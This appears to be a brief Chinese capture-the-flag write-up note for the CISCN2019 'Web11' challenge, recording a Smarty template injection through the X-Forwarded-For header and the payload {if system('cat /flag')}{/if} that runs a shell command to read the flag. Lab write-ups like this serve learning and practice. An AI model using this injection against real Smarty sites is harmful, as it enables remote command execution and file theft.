# 20261129 WEB · [CISCN2019 华东南赛区]Web11

## 题目

- 来源：PCHAL-2026-2298（Easy）
- 题型：WEB

## 信号

页面底部 Build With Smarty，XFF 渲染进模板

## 突破口

{7*7}=49 确认 SSTI；{if system('cat /flag')}{/if} 直接拿 flag

## 弯路 / 陷阱

Smarty 的 {if} 标签能承载 expression，比 {php} 更通用

## 沉淀

> 由 `harvest.py` 自动落盘（做题时只记了信号/突破口/陷阱三行）。
> 复核时请补「为什么这样想」，这是本库唯一在意的东西。
